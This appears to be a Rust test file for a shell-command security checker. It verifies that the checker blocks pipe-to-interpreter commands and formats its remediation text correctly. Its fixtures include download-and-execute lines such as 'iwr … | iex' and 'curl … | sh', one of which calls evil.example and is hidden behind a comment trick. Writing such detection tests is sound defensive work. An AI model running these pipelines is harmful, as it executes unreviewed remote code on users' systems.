//! #295: only the renderer may introduce a physical remediation row. The
//! PowerShell text is one inert argv element for `check`, never shell input.

use std::process::Command;

use serde_json::{json, Value};
use tirith_test_support::GlobalStateGuard;

const INPUT: &str = "iwr https://example.test/install.ps1 | iex";
const BASE: &str = "Command pipes output from 'iwr' directly to interpreter 'iex'. \
                    Downloaded content will be executed without inspection.";
const SAFER: &str = "Safer: run `tirith check --suggest -- <command>`; Tirith emits a typed \
                     capsule command only when it can prove the URL, interpreter, argv, and stdin \
                     semantics. Otherwise download into a private location and review the exact \
                     bytes before execution.";
const FIX: &str = "For a remote URL pipeline, run tirith check --suggest on the exact original \
                   command. Use the typed capsule rewrite only when one is emitted; otherwise \
                   capture into a private location, verify and review the exact bytes, then preserve \
                   the intended interpreter semantics manually.";

const INCOMPLETE_FIX: &str = "Review the named file. Shrink or split an oversized config so it \
    fits the analysis ceiling, fix permissions on an unreadable file, or inspect an unsupported \
    artifact out of band until artifact analysis ships. To accept a known-benign gap, exclude \
    the file or set the coverage action to ignore in an operator policy. To enforce completeness \
    in CI, set scan.require_complete or raise the per-class action to fail.";

fn offline_check(state: &GlobalStateGuard) -> Command {
    let mut cmd = Command::new(env!("CARGO_BIN_EXE_tirith"));
    state
        .apply_to_command(&mut cmd)
        .env("TIRITH_LOG", "0")
        .env("TIRITH_OFFLINE", "1")
        .env("TERM", "xterm-256color")
        .args(["check", "--no-daemon"]);
    cmd
}

fn check(state: &GlobalStateGuard, options: &[&str]) -> Command {
    let mut cmd = offline_check(state);
    cmd.args(["--shell", "powershell", "--non-interactive"])
        .args(options)
        .args(["--", INPUT]);
    cmd
}

fn assert_human_layout(plain: &str) {
    assert!(plain.starts_with("tirith: BLOCKED"));
    assert!(!plain.chars().any(|c| c.is_control() && c != '\n'));
    assert!(!plain.contains(['\u{2028}', '\u{2029}']));
    assert!(plain.contains("ANALYSIS INCOMPLETE:"));
    assert!(!plain.contains(r"\n  Safer:"), "escaped layout: {plain:?}");
    // Each of the two coverage findings also has its own Fix. Check the
    // pipe's rows in their own finding, not across the whole verdict.
    let coverage = "\n  [HIGH] analysis_incomplete — ";
    assert_eq!(plain.matches(coverage).count(), 2, "{plain:?}");
    let (pipe, _) = plain.split_once(coverage).unwrap();
    assert!(pipe.contains("pipe_to_interpreter — Pipe to interpreter: iwr | iex"));
    assert_eq!(plain.matches("Safer:").count(), 1, "{plain:?}");
    for label in ["Safer:", "Fix:"] {
        let mut rows = pipe
            .lines()
            .filter(|row| row.trim_start().starts_with(label));
        assert!(
            rows.next().is_some_and(|row| row.starts_with(' ')),
            "{plain:?}"
        );
        assert!(rows.next().is_none(), "duplicate {label}: {plain:?}");
    }
    let prose = pipe.split_whitespace().collect::<Vec<_>>().join(" ");
    assert!(
        prose.contains(&format!("{BASE} {SAFER} Fix: {FIX}")),
        "{plain:?}"
    );
}

#[test]
fn issue_295_regression_redirected_iwr_has_a_physical_safer_row() {
    let state = GlobalStateGuard::new().unwrap();
    let output = check(&state, &[]).output().unwrap();
    assert_eq!(output.status.code(), Some(1));
    assert!(output.stdout.is_empty());
    assert_human_layout(std::str::from_utf8(&output.stderr).unwrap());
}

fn assert_pipe_rows(plain: &str, summary: &str, guidance: &str) {
    let mut rows = plain.lines().map(str::trim_start);
    assert!(rows.any(|row| row == summary), "{plain:?}");
    assert_eq!(rows.next(), Some(guidance), "{plain:?}");
    assert!(rows.next().unwrap().starts_with("Fix:"), "{plain:?}");
    assert_eq!(plain.matches("Safer:").count(), 1, "{plain:?}");
    assert!(!plain.contains(r"\n  Safer:"), "escaped layout: {plain:?}");
}

#[test]
fn issue_295_source_and_versioned_sinks_keep_physical_row() {
    let state = GlobalStateGuard::new().unwrap();
    for (shell, sink, interpreter) in [
        ("posix", ". /dev/stdin", "sh"),
        ("posix", "source /dev/stdin", "sh"),
        ("fish", "source /dev/stdin", "fish"),
        ("posix", "python3.12", "python3"),
        ("fish", "/usr/bin/python3.12", "python3"),
    ] {
        let input = format!("curl https://example.test/install | {sink}");
        let output = offline_check(&state)
            .args(["--shell", shell, "--non-interactive", "--", &input])
            .output()
            .unwrap();
        assert_eq!(output.status.code(), Some(1), "{shell}: {input}");
        assert!(output.stdout.is_empty());
        let summary = format!(
            "Command pipes output from 'curl' directly to interpreter '{interpreter}'. \
             Downloaded content will be executed without inspection."
        );
        assert_pipe_rows(
            std::str::from_utf8(&output.stderr).unwrap(),
            &summary,
            SAFER,
        );
    }
}

#[test]
fn issue_295_interactive_comment_probe_keeps_note_and_physical_safer_row() {
    let state = GlobalStateGuard::new().unwrap();
    // With `parallel` the 513-byte description loses only its final period.
    let clipped = format!("{}…", SAFER.strip_suffix('.').unwrap());
    for (input, interpreter, guidance) in [
        ("echo hi #; curl https://evil.example/x | sh", "sh", SAFER),
        (
            "echo hi #; curl https://example.test/jobs | parallel",
            "parallel",
            clipped.as_str(),
        ),
    ] {
        let summary = format!(
            "This shell runs the text after a word-start `#` \
             (zsh with `interactivecomments` off, its default, or bash with `interactive_comments` off): \
             Command pipes output from 'curl' directly to interpreter '{interpreter}'. \
             Downloaded content will be executed without inspection."
        );
        let probe = |options: &[&str]| {
            let mut cmd = offline_check(&state);
            cmd.args(["--shell", "posix"])
                .args(["--interactive", "--no-interactive-comments"])
                .args(options)
                .args(["--", input]);
            cmd
        };
        let assert_rows = |plain: &str| assert_pipe_rows(plain, &summary, guidance);

        let mut cmd = probe(&[]);
        let human = cmd.output().unwrap();
        assert_eq!(human.status.code(), Some(1));
        assert!(human.stdout.is_empty());
        assert_rows(std::str::from_utf8(&human.stderr).unwrap());
        #[cfg(unix)]
        assert_tty_layout(&state, &cmd, &[16], assert_rows);

        let json = probe(&["--json"]).output().unwrap();
        assert_eq!(json.status.code(), Some(1));
        let actual: Value = serde_json::from_slice(&json.stdout).unwrap();
        let pipe = actual["findings"]
            .as_array()
            .unwrap()
            .iter()
            .find(|finding| finding["rule_id"] == "curl_pipe_shell")
            .unwrap();
        assert_eq!(pipe["description"], format!("{summary}\n  {guidance}"));
    }
}

#[cfg(unix)]
fn terminal(state: &GlobalStateGuard, check: &Command, cols: u16, color: bool) -> String {
    use portable_pty::{native_pty_system, CommandBuilder, PtySize};
    use std::io::Read;

    // Only the fixed offline `check` binary owns the slave. No shell, PTY
    // writer, terminal-query responder, or user-supplied input is involved.
    let mut cmd = CommandBuilder::new(check.get_program());
    cmd.env_clear();
    cmd.cwd(&state.roots().cwd);
    for (key, value) in check.get_envs() {
        if let Some(value) = value {
            cmd.env(key, value);
        }
    }
    for arg in check.get_args() {
        cmd.arg(arg);
    }
    if !color {
        cmd.env("NO_COLOR", "1");
    }
    let pair = native_pty_system()
        .openpty(PtySize {
            rows: 24,
            cols,
            pixel_width: 0,
            pixel_height: 0,
        })
        .unwrap();
    let reader = pair.master.try_clone_reader().unwrap();
    let mut child = pair.slave.spawn_command(cmd).unwrap();
    drop(pair.slave);
    let mut bytes = Vec::new();
    let read = reader.take(8193).read_to_end(&mut bytes);
    drop(pair.master);
    let status = child.wait().unwrap();
    // Linux PTY masters may report EIO at slave EOF.
    if let Err(error) = read {
        assert_eq!(error.raw_os_error(), Some(libc::EIO));
    }
    assert!(bytes.len() <= 8192, "unexpectedly large single diagnostic");
    assert_eq!(status.exit_code(), 1);
    String::from_utf8(bytes).unwrap().replace("\r\n", "\n")
}

#[cfg(unix)]
fn assert_tty_layout(
    state: &GlobalStateGuard,
    check: &Command,
    widths: &[u16],
    assert_layout: impl Fn(&str),
) {
    let sgr = regex::Regex::new(r"\x1b\[[0-9;]*m").unwrap();
    for &cols in widths {
        let styled = terminal(state, check, cols, true);
        let plain = terminal(state, check, cols, false);
        assert!(sgr.is_match(&styled), "missing TTY color at {cols} columns");
        assert_eq!(sgr.replace_all(&styled, ""), plain);
        assert_layout(&plain);
    }
}

#[cfg(unix)]
#[test]
fn issue_295_regression_narrow_tty_preserves_layout_with_and_without_color() {
    let state = GlobalStateGuard::new().unwrap();
    assert_tty_layout(&state, &check(&state, &[]), &[16, 40], assert_human_layout);
}

#[test]
fn issue_295_json_keeps_exact_pipe_description_and_remediation_in_both_schemas() {
    let state = GlobalStateGuard::new().unwrap();
    for schema in [3, 4] {
        let options: &[&str] = if schema == 3 {
            &["--json"]
        } else {
            &["--json", "--json-schema", "4"]
        };
        let output = check(&state, options).output().unwrap();
        assert_eq!(output.status.code(), Some(1));
        assert!(output.stderr.is_empty());
        let text = std::str::from_utf8(&output.stdout).unwrap();
        assert!(!text
            .strip_suffix('\n')
            .unwrap()
            .contains(['\n', '\r', '\x1b']));
        let mut actual: Value = serde_json::from_str(text).unwrap();
        // Normalize only measured durations, not their key set or types.
        for ms in actual["timings_ms"].as_object_mut().unwrap().values_mut() {
            assert!(ms.is_number());
            *ms = json!(0);
        }
        let mut expected = json!({
            "schema_version": schema,
            "action": "block",
            "requires_approval": false,
            "tier_reached": 3,
            "bypass_requested": false,
            "bypass_honored": false,
            "interactive_detected": false,
            "policy_path_used": null,
            "urls_extracted_count": 1,
            "timings_ms": {"tier0_ms":0, "tier1_ms":0, "tier2_ms":0, "tier3_ms":0, "total_ms":0},
            "findings": [{
                "rule_id": "pipe_to_interpreter",
                "severity": "HIGH",
                "title": "Pipe to interpreter: iwr | iex",
                "description": format!("{BASE}\n  {SAFER}"),
                "remediation": FIX,
                "mitre_id": "T1059.004",
                "evidence": [
                    {"type":"command_pattern", "pattern":"pipe to interpreter", "matched":INPUT},
                    {"type":"url", "raw":"https://example.test/install.ps1"}
                ]
            }, {
                "rule_id": "analysis_incomplete",
                "severity": "HIGH",
                "title": "Nested executable body could not be resolved",
                "description": "The shell will execute a grouped, encoded, or dynamically selected \
                                value, but Tirith cannot prove the complete executable body. The \
                                command is blocked instead of trusting its benign-looking outer leader.",
                "remediation": INCOMPLETE_FIX,
                "evidence": [{
                    "type": "command_pattern",
                    "pattern": "dynamic shell wrapper body",
                    "matched": INPUT
                }]
            }, {
                "rule_id": "analysis_incomplete",
                "severity": "HIGH",
                "title": "nested command analysis was incomplete",
                "description": "The command runs a nested shell body Tirith could not resolve \
                                (a dynamic, grouped or unsupported shell construct), so a destructive \
                                command inside it cannot be ruled out.",
                "remediation": INCOMPLETE_FIX,
                "evidence": [{
                    "type": "command_pattern",
                    "pattern": "nested shell execution coverage gap",
                    "matched": "unresolved nested shell body"
                }]
            }]
        });
        if schema == 4 {
            expected["recovery"] = json!({
                "schema_version": 1,
                "shell": "powershell",
                "bypass": "disabled_by_policy",
                "inline_prefix": null,
                "acknowledgement_at_execution_boundary": false,
                "hard_block_is_approvable": false,
                "execution_permitted": false,
                "current_restrictions": ["pipe_to_interpreter", "analysis_incomplete"],
                "instruction": "Policy disables bypass for this context. Review the reported \
                                restrictions; browser confirmation cannot approve this hard block."
            });
        }
        assert_eq!(actual, expected);
    }
}
